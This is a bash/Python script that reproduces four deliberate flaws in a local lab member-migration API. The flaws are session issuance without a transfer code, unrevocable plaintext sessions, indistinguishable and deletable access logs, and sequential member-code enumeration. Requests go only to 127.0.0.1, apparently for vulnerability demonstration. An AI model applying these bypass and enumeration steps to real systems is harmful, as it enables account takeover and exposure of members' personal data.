#!/usr/bin/env bash
# 脆弱性のある構成（main）で、4つの層の不備が成立することを確かめる。
# 送信先は 127.0.0.1 だけ。1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
# このコピー専用の Compose プロジェクト名（COMPOSE_PROJECT_NAME）を決め、接続先を照合する。
# 2つの入口の /ready が同じ boot_id を返し、それがこのディレクトリの api コンテナと一致するまで、何も送らない。
# shellcheck source=scripts/lab_env.sh
source scripts/lab_env.sh
lab_verify_target

python3 - <<'PY'
import json
import os
import secrets
import subprocess
import sys
import urllib.error
import urllib.request

BASE = f"http://127.0.0.1:{os.environ['LAB_PORT']}"
OPS = f"http://127.0.0.1:{os.environ['LAB_OPS_PORT']}"
OPS_TOKEN = "ops-demo-token-01"
DB_NAME = "lab_member_app"


def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


def http(method, url, body=None, token=None):
    data = None
    headers = {}
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            status, raw = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        status, raw = e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # 接続できないのは「拒否された」ではなく検査の失敗
        print(f"ERROR: request failed ({method} {url}): {e}", file=sys.stderr)
        sys.exit(1)
    try:
        parsed = json.loads(raw)
    except ValueError:
        parsed = None
    return status, parsed, raw


def psql(sql):
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "db", "psql", "-U", "postgres", "-d", DB_NAME,
         "-v", "ON_ERROR_STOP=1", "-q", "-t", "-A", "-c", sql],
        stdin=subprocess.DEVNULL, capture_output=True, text=True,
    )
    if p.returncode != 0:
        print(f"ERROR: psql failed (rc={p.returncode}): {p.stderr.strip()}", file=sys.stderr)
        sys.exit(1)
    return p.stdout.strip()


def migrate(member_code, transfer_code="__omit__"):
    body = {"legacy_member_code": member_code}
    if transfer_code != "__omit__":
        body["transfer_code"] = transfer_code
    return http("POST", f"{BASE}/api/migration/session", body)


def expect_issued(label, member_code, transfer_code="__omit__"):
    status, data, raw = migrate(member_code, transfer_code)
    if status != 200 or not isinstance(data, dict) or not data.get("session_token") or not isinstance(data.get("session_id"), int):
        fail(f"{label}: expected 200 with session_id and session_token, got {status} {raw[:200]}")
    if data.get("member_code") != member_code:
        fail(f"{label}: issued session is for {data.get('member_code')}, expected {member_code}")
    return data


def read_me(label, token, member_code):
    status, data, raw = http("GET", f"{BASE}/api/me", token=token)
    if status != 200 or not isinstance(data, dict):
        fail(f"{label}: expected 200 from /api/me, got {status} {raw[:200]}")
    expected_email = f"member{member_code.split('-')[1]}@example.invalid"
    if data.get("member_code") != member_code or data.get("email") != expected_email:
        fail(f"{label}: /api/me returned {data.get('member_code')} / {data.get('email')}, expected {member_code} / {expected_email}")
    return data


# ---------------------------------------------------------------------------
print("=== [1] Authentication layer: a session is issued without the transfer code ===")
third = expect_issued("no transfer_code for LM-1002", "LM-1002")
prof = read_me("third-party session", third["session_token"], "LM-1002")
for key in ("email", "birth_date", "gender", "prefecture", "favorite_store"):
    if not prof.get(key):
        fail(f"third-party session: profile field {key} is missing")

# 対照：照合の処理そのものはある（誤ったコードは 401）。正しいコードなら通る。
status, data, raw = migrate("LM-1002", "xfer-demo-wrong-code")
if status != 401 or data != {"detail": "transfer_code_mismatch"}:
    fail(f"control (wrong transfer_code): expected 401 transfer_code_mismatch, got {status} {raw[:200]}")
owner = expect_issued("control (correct transfer_code for LM-1002)", "LM-1002", "xfer-demo-1002-a")

# 送らなければ照合されない。空文字・null も同じ扱い。
expect_issued("empty transfer_code for LM-1003", "LM-1003", "")
expect_issued("null transfer_code for LM-1003", "LM-1003", None)
# コードを発行していない会員（LM-1006）でも発行される
expect_issued("no transfer_code for LM-1006 (no code was ever issued)", "LM-1006")
# 期限切れのコードも通る（LM-1005 のコードは DB 上で期限切れ）
expired_rows = psql("SELECT count(*) FROM legacy_transfer_codes c JOIN lab_members m ON m.member_id = c.member_id "
                    "WHERE m.member_code = 'LM-1005' AND c.expires_at <= now();")
if expired_rows != "1":
    fail(f"expected the demo code of LM-1005 to be expired in the DB, got {expired_rows} expired rows")
expect_issued("expired transfer_code for LM-1005", "LM-1005", "xfer-demo-1005-old")
# 使用済みの扱い：この実行のために DB の管理者で LM-1002 のコードを1つ足して確かめる（何度流しても同じ結果になる）
probe_code = f"reproduce-xfer-{secrets.token_hex(8)}"
probe_hash = f"encode(sha256('{probe_code}'::bytea), 'hex')"
added = psql("INSERT INTO legacy_transfer_codes (member_id, code_sha256, expires_at) "
             f"SELECT member_id, {probe_hash}, now() + interval '1 hour' FROM lab_members WHERE member_code = 'LM-1002' "
             "RETURNING code_id;")
if not added.isdigit():
    fail(f"could not add a transfer code for LM-1002 (got {added!r})")
expect_issued("fresh transfer_code for LM-1002", "LM-1002", probe_code)
# 正しいコードで発行しても、そのコードは使用済みにならない（consumed_at が空のまま）
state = psql(f"SELECT coalesce(consumed_at::text, 'NULL') FROM legacy_transfer_codes WHERE code_sha256 = {probe_hash};")
if state != "NULL":
    fail(f"expected consumed_at of the code to stay empty after it issued a session, got {state}")
# 同じコードの再利用も拒否しない
expect_issued("reused transfer_code for LM-1002", "LM-1002", probe_code)
# DB 上で使用済みにしたコードでも通る（consumed_at を見ていない）。確かめるために DB の管理者で使用済みにする
marked = psql(f"UPDATE legacy_transfer_codes SET consumed_at = now() WHERE code_sha256 = {probe_hash} "
              "AND consumed_at IS NULL RETURNING code_id;")
if marked != added:
    fail(f"could not mark the code as consumed in the DB (got {marked!r})")
expect_issued("transfer_code marked as consumed in the DB, for LM-1002", "LM-1002", probe_code)
# 会員コードが在るかどうかが応答で分かる
status, data, raw = migrate("LM-9999")
if status != 404 or data != {"detail": "member_not_found"}:
    fail(f"unknown member: expected 404 member_not_found, got {status} {raw[:200]}")
print("REPRODUCED [1]: sessions were issued for LM-1002, LM-1003 and LM-1006 from the member code alone; "
      "an expired code, a reused code and a code marked as consumed in the DB were accepted (using a code does not "
      "mark it consumed); 404 tells whether a member code exists.")

# ---------------------------------------------------------------------------
print("=== [2] Revocation layer: an issued session cannot be revoked and never expires ===")
status, data, raw = http("GET", f"{OPS}/ops/access-logs?after_log_id=0", token=OPS_TOKEN)
if status != 200 or not isinstance(data, dict) or not isinstance(data.get("logs"), list):
    fail(f"control (operator entrance is working): expected 200 with logs, got {status} {raw[:200]}")
status, data, raw = http("POST", f"{OPS}/ops/sessions/revoke", {"session_ids": [third["session_id"]]}, token=OPS_TOKEN)
if status != 404:
    fail(f"expected 404 (no revoke endpoint) from POST /ops/sessions/revoke, got {status} {raw[:200]}")
read_me("third-party session after the revoke attempt", third["session_token"], "LM-1002")
cols = psql("SELECT string_agg(column_name, ',' ORDER BY column_name) FROM information_schema.columns "
            "WHERE table_schema = 'public' AND table_name = 'app_sessions';")
if cols != "issued_at,member_id,session_id,session_token":
    fail(f"expected app_sessions to have only issued_at,member_id,session_id,session_token (no revocation or expiry column), got {cols}")
stored = psql(f"SELECT count(*) FROM app_sessions WHERE session_id = {int(third['session_id'])} "
              f"AND session_token = '{third['session_token']}';")
if stored != "1":
    fail(f"expected the session token to be stored in plaintext in app_sessions, got count={stored}")
print("REPRODUCED [2]: POST /ops/sessions/revoke is 404, the third-party session still works, "
      "app_sessions has no revocation or expiry column, and the token is stored in plaintext.")

# ---------------------------------------------------------------------------
print("=== [3] Record layer: access records cannot tell the member's own session from the third party's ===")
start_id = int(psql("SELECT coalesce(max(log_id), 0) FROM profile_access_logs;"))
read_me("third-party session", third["session_token"], "LM-1002")
read_me("member's own session", owner["session_token"], "LM-1002")
status, data, raw = http("GET", f"{OPS}/ops/access-logs?member_code=LM-1002&after_log_id={start_id}", token=OPS_TOKEN)
if status != 200 or not isinstance(data, dict) or not isinstance(data.get("logs"), list):
    fail(f"expected 200 with logs from /ops/access-logs, got {status} {raw[:200]}")
logs = data["logs"]
if len(logs) != 2:
    fail(f"expected exactly 2 new access records for LM-1002, got {len(logs)}: {logs}")
for row in logs:
    if set(row.keys()) != {"log_id", "occurred_at", "member_code", "action"}:
        fail(f"expected access records to have only log_id, occurred_at, member_code, action; got {sorted(row.keys())}")
rest = [{k: v for k, v in row.items() if k not in ("log_id", "occurred_at")} for row in logs]
if rest[0] != rest[1] or rest[0] != {"member_code": "LM-1002", "action": "profile_read"}:
    fail(f"expected the two records to be identical apart from id and time, got {rest}")

# アプリの接続ロールで記録を消せる（確かめたあと ROLLBACK するので記録は残る）
probe = (
    "import os, psycopg\n"
    "conn = psycopg.connect(os.environ['DATABASE_URL'])\n"
    f"cur = conn.execute('DELETE FROM profile_access_logs WHERE log_id > {start_id}')\n"
    "print('DELETED', cur.rowcount)\n"
    "conn.rollback()\n"
    "conn.close()\n"
)
p = subprocess.run(["docker", "compose", "exec", "-T", "api", "python3", "-c", probe],
                   stdin=subprocess.DEVNULL, capture_output=True, text=True)
if p.returncode != 0 or p.stdout.strip() != "DELETED 2":
    fail(f"expected the app role to be able to delete the 2 records (then rolled back), got rc={p.returncode} out={p.stdout.strip()!r} err={p.stderr.strip()[-200:]!r}")
remaining = psql(f"SELECT count(*) FROM profile_access_logs WHERE log_id > {start_id};")
if remaining != "2":
    fail(f"expected the 2 records to remain after ROLLBACK, got {remaining}")
print("REPRODUCED [3]: the 2 reads of LM-1002 (third party and owner) are recorded identically "
      "(no session reference), and the app role can delete access records.")

# ---------------------------------------------------------------------------
print("=== [4] Detection layer: member codes can be walked in sequence with no record and no alert ===")
walked = []
for n in range(1001, 1007):
    code = f"LM-{n}"
    sess = expect_issued(f"no transfer_code for {code}", code)
    read_me(f"session for {code}", sess["session_token"], code)
    walked.append(code)
for path in ("/ops/alerts", "/ops/issue-logs"):
    status, data, raw = http("GET", f"{OPS}{path}", token=OPS_TOKEN)
    if status != 404:
        fail(f"expected 404 (no such endpoint) from GET {path}, got {status} {raw[:200]}")
tables = psql("SELECT string_agg(table_name, ',' ORDER BY table_name) FROM information_schema.tables "
              "WHERE table_schema = 'public';")
if tables != "app_sessions,lab_members,lab_operators,legacy_transfer_codes,profile_access_logs":
    fail(f"expected no table that records issuance attempts, got tables: {tables}")
print(f"REPRODUCED [4]: sessions for {len(walked)} members ({walked[0]}..{walked[-1]}) were issued in sequence "
      "from member codes alone; there is no issuance record and no alert endpoint.")

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
